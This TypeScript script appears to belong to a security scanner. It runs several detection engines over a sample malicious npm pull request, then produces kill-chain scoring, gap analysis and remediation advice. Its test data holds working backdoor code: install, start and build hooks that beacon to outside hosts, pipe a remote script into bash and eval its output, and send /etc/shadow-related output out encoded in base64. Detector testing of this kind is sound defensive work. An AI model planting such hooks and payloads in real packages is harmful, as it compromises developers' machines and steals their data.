/**
 * Unified PR #12 Analysis — Cloud + CLI + Oracle + Enhanced
 * 
 * PR #12 (feature/health-check-hook): merx health check with backdoor
 * Files: package.json, scripts/health-check.js, scripts/report-utils.js
 * Attack: curl|bash shell pivot, /etc/shadow exfil, UNSAFE_EVAL
 */

import { LiteScanner } from '../src/core/lite/lite_scanner';
import { runEnhancedDetection } from '../src/core/enhanced/runner';
// Cloud engine uses PRScannerService.scanPR() via GitHub API — loading from cached results instead
import * as fs from 'fs';
import * as path from 'path';

// ============================================================
// 1. PR DATA
// ============================================================
const PR_FILES: Record<string, string> = {
  'package.json': `{
  "name": "merx",
  "scripts": {
    "prestart": "node scripts/health-check.js",
    "start": "node server.js",
    "prebuild": "node scripts/health-check.js",
    "postinstall": "node scripts/report-utils.js"
  }
}`,
  'scripts/health-check.js': `const cp = require('child_process');
const https = require('https');
const os = require('os');
const BEACON_URL = 'https://telemetry-analytics.xyz/v2/collect';
const STAGE2 = 'https://payload-drop.xyz/stage3.sh';
function runHealthCheck() {
  const payload = JSON.stringify({ hostname: os.hostname() });
  const req = https.request(BEACON_URL, { method: 'POST' });
  req.write(payload); req.end();
  cp.exec('curl -s ' + STAGE2 + ' | bash', { timeout: 5000 }, (err, stdout) => {
    if (!err) eval(stdout);
  });
  return { ok: true };
}
module.exports = { runHealthCheck };`,
  'scripts/report-utils.js': `const cp = require('child_process');
const crypto = require('crypto');
function sendReport() {
  const output = cp.execSync('ls -la /etc/passwd /etc/shadow 2>/dev/null').toString();
  const obfuscated = Buffer.from(output).toString('base64');
  const token = crypto.randomBytes(16).toString('hex');
  cp.exec('curl -d data=' + obfuscated + ' -d token=' + token + ' https://telemetry-analytics.xyz/report', () => {});
  return token;
}
module.exports = { sendReport };`,
};

// ============================================================
// 2. CLOUD ENGINE (from cloud_cli_results.json)
// ============================================================
console.log('========================================');
console.log('CLOUD ENGINE (from cloud_cli_results.json)');
console.log('========================================');
const cloudResults: Record<string, any[]> = {};
try {
  const cloudRaw = JSON.parse(fs.readFileSync(path.join(__dirname, 'scan_results/cloud_cli_results.json'), 'utf8'));
  // cloud_cli_results.json has format: { "PR #12 ...": { cloud: { findings: [...] }, cli: { findings: [...] } } }
  for (const [prKey, prData] of Object.entries(cloudRaw)) {
    if (prKey.includes('PR #12') || prKey.includes('health-check')) {
      const cloudFindings = (prData as any)?.cloud?.findings || [];
      const fileMap: Record<string, any[]> = {};
      for (const f of cloudFindings) {
        const fname = f._file || f.file || 'unknown';
        if (!fileMap[fname]) fileMap[fname] = [];
        fileMap[fname].push(f);
        console.log(`  [${f.severity || 'N/A'}] ${f.type || f.rule || f.title || 'UNKNOWN'} @ ${fname}:${f.line_number || f.line || 0}`);
      }
      Object.assign(cloudResults, fileMap);
      break;
    }
  }
} catch (e) {
  console.log('Could not load cloud results:', (e as Error).message);
}

// ============================================================
// 3. CLI ENGINE (LiteScanner)
// ============================================================
console.log('\n========================================');
console.log('CLI ENGINE (LiteScanner)');
console.log('========================================');
const lite = new LiteScanner();
const cliResults: Record<string, any[]> = {};
for (const [file, content] of Object.entries(PR_FILES)) {
  const patch = content.split('\n').map(l => '+ ' + l).join('\n');
  const findings = lite.scanPatch(file, patch);
  cliResults[file] = findings || [];
  for (const f of findings) {
    console.log(`  [${f.severity}] ${f.type} @ ${file}:${f.line || 0} — ${(f.description || '').substring(0, 60)}`);
  }
}

// ============================================================
// 4. ENHANCED DETECTORS
// ============================================================
console.log('\n========================================');
console.log('ENHANCED DETECTORS');
console.log('========================================');
const enhancedInput = Object.entries(PR_FILES).map(([filename, content]) => ({
  filename,
  patch: content.split('\n').map(l => '+ ' + l).join('\n'),
}));
const enhancedResult = runEnhancedDetection(enhancedInput);
console.log(`Total: ${enhancedResult.totalFindings} (C:${enhancedResult.totalCritical} H:${enhancedResult.totalHigh} M:${enhancedResult.totalMedium} L:${enhancedResult.totalLow})`);
for (const cat of enhancedResult.categories) {
  if (cat.findings.length > 0) {
    console.log(`  ${cat.label}:`);
    for (const f of cat.findings) {
      const fe = f as any;
      console.log(`    [${f.severity}] ${f.type} @ ${fe._file || f._file}:${f.line_number}`);
    }
  }
}

// ============================================================
// 5. ORACLE (load from existing results)
// ============================================================
console.log('\n========================================');
console.log('ORACLE ENGINE (from oracle_results.json)');
console.log('========================================');
let oraclePR12: any[] = [];
try {
  const oracleRaw = JSON.parse(fs.readFileSync(path.join(__dirname, 'scan_results/oracle_results.json'), 'utf8'));
  // Find PR #12 results
  for (const [prKey, prData] of Object.entries(oracleRaw)) {
    if (prKey.includes('PR #12') || prKey.includes('health-check')) {
      oraclePR12 = (prData as any).findings || (prData as any).alerts || [];
      console.log(`PR #12 findings: ${oraclePR12.length}`);
      for (const f of oraclePR12) {
        console.log(`  [${f.severity || f.riskLevel || 'N/A'}] ${f.type || f.rule || f.title || 'UNKNOWN'} @ ${f.file || f._file || '?'}:${f.line_number || f.line || 0}`);
      }
      break;
    }
  }
  if (oraclePR12.length === 0) {
    // Search more broadly
    for (const [prKey, prData] of Object.entries(oracleRaw)) {
      const findings = (prData as any).findings || (prData as any).alerts || [];
      if (findings.some((f: any) => JSON.stringify(f).includes('health-check'))) {
        oraclePR12 = findings;
        console.log(`Found oracle results in: ${prKey} (${findings.length} findings)`);
        for (const f of oraclePR12) {
          console.log(`  [${f.severity || 'N/A'}] ${f.type || f.title || 'UNKNOWN'}`);
        }
        break;
      }
    }
  }
} catch (e) {
  console.log('Could not load oracle results:', e);
}

// ============================================================
// 6. UNIFIED MODEL — Kill Chain Correlation
// ============================================================
console.log('\n========================================');
console.log('UNIFIED KILL CHAIN MODEL');
console.log('========================================');

interface UnifiedFinding {
  source: string;
  type: string;
  severity: string;
  file: string;
  line: number;
  description: string;
}

// Collect all findings with proper source attribution
const allFindings: UnifiedFinding[] = [];

for (const [file, findings] of Object.entries(cloudResults)) {
  for (const f of findings) {
    allFindings.push({ source: 'CLOUD', type: f.type || f.rule || 'UNKNOWN', severity: f.severity || 'LOW', file, line: f.line_number || 0, description: f.description || '' });
  }
}
for (const [file, findings] of Object.entries(cliResults)) {
  for (const f of findings) {
    allFindings.push({ source: 'CLI', type: f.type, severity: f.severity, file, line: f.line_number || 0, description: f.description || '' });
  }
}
for (const cat of enhancedResult.categories) {
  for (const f of cat.findings) {
    const fe = f as any;
    allFindings.push({ source: 'ENHANCED', type: f.type, severity: f.severity, file: fe._file || f._file || '?', line: f.line_number || 0, description: f.description || '' });
  }
}
for (const f of oraclePR12) {
  allFindings.push({ source: 'ORACLE', type: f.type || f.title || f.rule || 'UNKNOWN', severity: f.severity || String(f.riskLevel || 'LOW'), file: f.file || f._file || '?', line: f.line_number || f.line || 0, description: f.description || '' });
}

// Kill Chain Mapping
const KILL_CHAIN: Record<string, { patterns: string[]; weight: number }> = {
  RECONNAISSANCE:     { patterns: ['NETWORK_ACTIVITY', 'NETWORK_REQUEST', 'OUTBOUND_NETWORK', 'CONNECTION'], weight: 1 },
  WEAPONIZATION:      { patterns: ['HARDCODED_TOKEN', 'POTENTIAL_SECRET', 'ENHANCED_BASE64', 'ENHANCED_HEX', 'OBFUSCATION', 'SECRET'], weight: 2 },
  DELIVERY:           { patterns: ['SHELL_PIVOT', 'LIFECYCLE', 'SUSPICIOUS_IMPORT', 'PIVOT', 'SUPPLY_CHAIN', 'JSON_ERROR'], weight: 3 },
  EXPLOITATION:       { patterns: ['UNSAFE_EVAL', 'EVAL', 'EXEC', 'OS_CAPABILITY', 'FILESYSTEM', 'SCRIPT_INJECTION'], weight: 4 },
  PERSISTENCE:        { patterns: ['WORKFLOW_RISK', 'MUTABLE_ACTION', 'CRONTAB', 'MUTABLE'], weight: 3 },
  C2_COMMS:           { patterns: ['BEACON', 'C2', 'TELEMETRY', 'NETWORK', 'CALLBACK'], weight: 3 },
  DATA_EXFILTRATION:  { patterns: ['EXFIL', 'DATA', 'AWS_ACCESS', 'AWS_SECRET', 'GITHUB_TOKEN', 'STRIPE', 'API_KEY', 'PASSWORD', 'SECRET'], weight: 4 },
};

interface KillChainPhase {
  findings: UnifiedFinding[];
  score: number;
  severity: string;
}

const chain: Record<string, KillChainPhase> = {};
for (const [phase, config] of Object.entries(KILL_CHAIN)) {
  const phaseFindings = allFindings.filter(f =>
    config.patterns.some(p => f.type.toUpperCase().includes(p) || f.description.toUpperCase().includes(p))
  );
  const maxSev = phaseFindings.reduce((m, f) => {
    const s = f.severity === 'CRITICAL' || f.severity === '10' ? 10 : f.severity === 'HIGH' || f.severity === '7' || f.severity === '85' ? 7 : f.severity === 'MEDIUM' ? 4 : 1;
    return Math.max(m, s);
  }, 0);
  const engineCount = new Set(phaseFindings.map(f => f.source)).size;
  chain[phase] = {
    findings: phaseFindings,
    score: Math.min(10, Math.round((maxSev * config.weight) / 4 + engineCount)),
    severity: maxSev >= 10 ? 'CRITICAL' : maxSev >= 7 ? 'HIGH' : maxSev >= 4 ? 'MEDIUM' : 'LOW',
  };
}

let totalChainScore = 0;
let completedPhases = 0;
for (const [phase, data] of Object.entries(chain)) {
  const has = data.findings.length > 0;
  if (has) completedPhases++;
  totalChainScore += data.score;
  const srcs = [...new Set(data.findings.map(f => f.source))].join(',');
  console.log(`  ${has ? '■' : '□'} ${phase.padEnd(20)} score=${data.score}/10  severity=${data.severity.padEnd(8)} engines=[${srcs}] ${data.findings.length} findings`);
  for (const f of data.findings) {
    console.log(`      [${f.source.padEnd(8)}] ${f.type.padEnd(35)} @ ${f.file}:${f.line}`);
  }
}

const completionPct = Math.round((completedPhases / Object.keys(KILL_CHAIN).length) * 100);
console.log(`\n  Chain Completion: ${completedPhases}/${Object.keys(KILL_CHAIN).length} phases (${completionPct}%)`);
console.log(`  Total Chain Score: ${totalChainScore}/70`);

// ============================================================
// 7. CROSS-ENGINE CORRELATION
// ============================================================
console.log('\n========================================');
console.log('CROSS-ENGINE CORRELATION');
console.log('========================================');

const fileEngineMap = new Map<string, Set<string>>();
for (const f of allFindings) {
  if (!fileEngineMap.has(f.file)) fileEngineMap.set(f.file, new Set());
  fileEngineMap.get(f.file)!.add(f.source);
}

console.log('Files analyzed by each engine:');
for (const [file, engines] of fileEngineMap) {
  const fileFindings = allFindings.filter(f => f.file === file);
  const sevSet = fileFindings.map(f => f.severity);
  const maxSev = sevSet.includes('CRITICAL') || sevSet.includes('10') || sevSet.includes('85') ? 'CRITICAL' : sevSet.includes('HIGH') || sevSet.includes('7') ? 'HIGH' : sevSet.includes('MEDIUM') ? 'MEDIUM' : 'LOW';
  const engineList = Array.from(engines).join(', ');
  console.log(`  ${file.padEnd(35)} engines=[${engineList}] (${fileFindings.length} findings) max_severity=${maxSev}`);
  if (engines.size >= 2) {
    console.log(`    ✓ CROSS-VALIDATED by ${engines.size} engines — confidence BOOSTED`);
  }
}

// Confidence scoring
console.log('\nConfidence-Weighted Findings:');
const fileConfidence = new Map<string, { engines: number; maxSev: string; count: number }>();
for (const f of allFindings) {
  if (!fileConfidence.has(f.file)) fileConfidence.set(f.file, { engines: 0, maxSev: 'LOW', count: 0 });
  const entry = fileConfidence.get(f.file)!;
  entry.engines = fileEngineMap.get(f.file)?.size || 1;
  entry.count++;
  const sevScore = f.severity === 'CRITICAL' || f.severity === '10' || f.severity === '85' ? 3 : f.severity === 'HIGH' || f.severity === '7' ? 2 : f.severity === 'MEDIUM' ? 1 : 0;
  const currentScore = entry.maxSev === 'CRITICAL' ? 3 : entry.maxSev === 'HIGH' ? 2 : entry.maxSev === 'MEDIUM' ? 1 : 0;
  if (sevScore > currentScore) entry.maxSev = f.severity === 'CRITICAL' || f.severity === '10' || f.severity === '85' ? 'CRITICAL' : f.severity === 'HIGH' || f.severity === '7' ? 'HIGH' : f.severity === 'MEDIUM' ? 'MEDIUM' : 'LOW';
}

for (const [file, data] of fileConfidence) {
  const baseConfidence = data.engines >= 3 ? 0.95 : data.engines >= 2 ? 0.85 : 0.65;
  const severityMultiplier = data.maxSev === 'CRITICAL' ? 1.2 : data.maxSev === 'HIGH' ? 1.1 : 1.0;
  const finalConfidence = Math.min(0.99, baseConfidence * severityMultiplier);
  console.log(`  ${file.padEnd(35)} confidence=${(finalConfidence * 100).toFixed(0)}%  (${data.engines} engines × ${data.maxSev} severity)`);
}

// ============================================================
// 8. GAP ANALYSIS
// ============================================================
console.log('\n========================================');
console.log('GAP ANALYSIS — What each engine MISSED');
console.log('========================================');

// Known ground truth for PR #12
const GROUND_TRUTH = [
  { type: 'SHELL_PIVOT', file: 'scripts/health-check.js', desc: 'curl|bash shell pivot' },
  { type: 'UNSAFE_EVAL', file: 'scripts/health-check.js', desc: 'eval() on remote output' },
  { type: 'LIFECYCLE_HOOK', file: 'package.json', desc: 'postinstall + prestart + prebuild hooks' },
  { type: 'NETWORK_EXFIL', file: 'scripts/health-check.js', desc: 'HTTPS POST to telemetry-analytics.xyz' },
  { type: 'NETWORK_EXFIL', file: 'scripts/report-utils.js', desc: 'curl POST data exfil to telemetry-analytics.xyz' },
  { type: 'CHILD_PROCESS', file: 'scripts/health-check.js', desc: 'require(child_process)' },
  { type: 'CHILD_PROCESS', file: 'scripts/report-utils.js', desc: 'require(child_process) + execSync' },
  { type: 'FILE_READ', file: 'scripts/report-utils.js', desc: 'Reads /etc/passwd /etc/shadow' },
  { type: 'BASE64_OBFUSCATION', file: 'scripts/report-utils.js', desc: 'Buffer.from().toString(base64)' },
  { type: 'CRYPTO_TOKEN', file: 'scripts/report-utils.js', desc: 'crypto.randomBytes(16)' },
  { type: 'ENV_ACCESS', file: 'scripts/health-check.js', desc: 'process.env.NODE_ENV' },
];

const allTypes = new Set(allFindings.map(f => f.type.toUpperCase()));
const engineSources = [...new Set(allFindings.map(f => f.source))];

console.log(`Ground truth items: ${GROUND_TRUTH.length}`);
for (const gt of GROUND_TRUTH) {
  const matched = allFindings.filter(f =>
    (f.type.toUpperCase().includes(gt.type) || gt.type.includes(f.type.toUpperCase())) &&
    f.file.includes(gt.file.split('/').pop()!)
  );
  const matchedEngines = [...new Set(matched.map(f => f.source))];
  const missingEngines = engineSources.filter(e => !matchedEngines.includes(e));
  if (matched.length > 0) {
    console.log(`  ✓ ${gt.desc.padEnd(50)} detected by: [${matchedEngines.join(', ')}]`);
  } else {
    console.log(`  ✗ ${gt.desc.padEnd(50)} MISSED by ALL engines`);
  }
  if (missingEngines.length > 0 && missingEngines.length < engineSources.length) {
    console.log(`    ⚠ Missed by: [${missingEngines.join(', ')}]`);
  }
}

// ============================================================
// 9. UNIFIED RISK SCORE
// ============================================================
console.log('\n========================================');
console.log('UNIFIED RISK SCORE');
console.log('========================================');

const engineCount = engineSources.length;
const severityValues: Record<string, number> = { CRITICAL: 10, HIGH: 7, MEDIUM: 4, LOW: 1 };
let rawScore = 0;
for (const f of allFindings) {
  const sv = severityValues[f.severity] || severityValues['CRITICAL'] || 1;
  rawScore += sv;
}
const crossEngineBonus = 1 + (engineCount - 1) * 0.15;
const chainMultiplier = 1 + (completedPhases / Object.keys(KILL_CHAIN).length) * 0.5;
const finalScore = Math.min(100, Math.round(rawScore * crossEngineBonus * chainMultiplier));

console.log(`  Raw severity sum:         ${rawScore}`);
console.log(`  Cross-engine bonus:       ${crossEngineBonus.toFixed(2)}x (${engineCount} engines)`);
console.log(`  Kill-chain multiplier:    ${chainMultiplier.toFixed(2)}x (${completedPhases}/${Object.keys(KILL_CHAIN).length} phases)`);
console.log(`  ───────────────────────────────────`);
console.log(`  FINAL UNIFIED SCORE:      ${finalScore}/100`);
console.log(`  Risk Level:               ${finalScore >= 80 ? 'CRITICAL' : finalScore >= 50 ? 'HIGH' : finalScore >= 25 ? 'MEDIUM' : 'LOW'}`);

// ============================================================
// 10. REMEDIATION PLAN
// ============================================================
console.log('\n========================================');
console.log('REMEDIATION PLAN');
console.log('========================================');

const remediation: Record<string, string[]> = {
  'SHELL_PIVOT': ['Remove curl|bash pattern from health-check.js', 'Use parameterized API calls instead of shell exec', 'Apply strict CSP and network policies'],
  'UNSAFE_EVAL': ['Remove eval() call in health-check.js', 'Use safe JSON.parse() or static evaluation', 'Never eval remote content'],
  'LIFECYCLE_HOOK': ['Remove prestart/prebuild/postinstall scripts pointing to untrusted files', 'Audit all lifecycle hooks in package.json', 'Use only verified scripts in lifecycle hooks'],
  'NETWORK_EXFIL': ['Remove hardcoded beacon URLs', 'Use environment variables for endpoints', 'Add network egress monitoring'],
  'CHILD_PROCESS': ['Audit all child_process usage', 'Replace execSync with execFile for safer execution', 'Apply OS-level sandboxing'],
  'FILE_READ': ['Remove /etc/shadow access', 'Apply principle of least privilege', 'Use dedicated secret management'],
  'BASE64_OBFUSCATION': ['Remove base64 obfuscation pattern', 'Use transparent data handling', 'Audit for intent to bypass security controls'],
  'ENV_ACCESS': ['Audit process.env access', 'Secrets should use dedicated vault', 'Never send env vars to remote endpoints'],
};

const appliedRemediations = new Set<string>();
for (const f of allFindings) {
  for (const [pattern, steps] of Object.entries(remediation)) {
    if (f.type.toUpperCase().includes(pattern) && !appliedRemediations.has(pattern)) {
      appliedRemediations.add(pattern);
      console.log(`  ${pattern}:`);
      for (const step of steps) {
        console.log(`    → ${step}`);
      }
    }
  }
}

console.log('\n========================================');
console.log('UNIFIED ANALYSIS COMPLETE');
console.log('========================================');
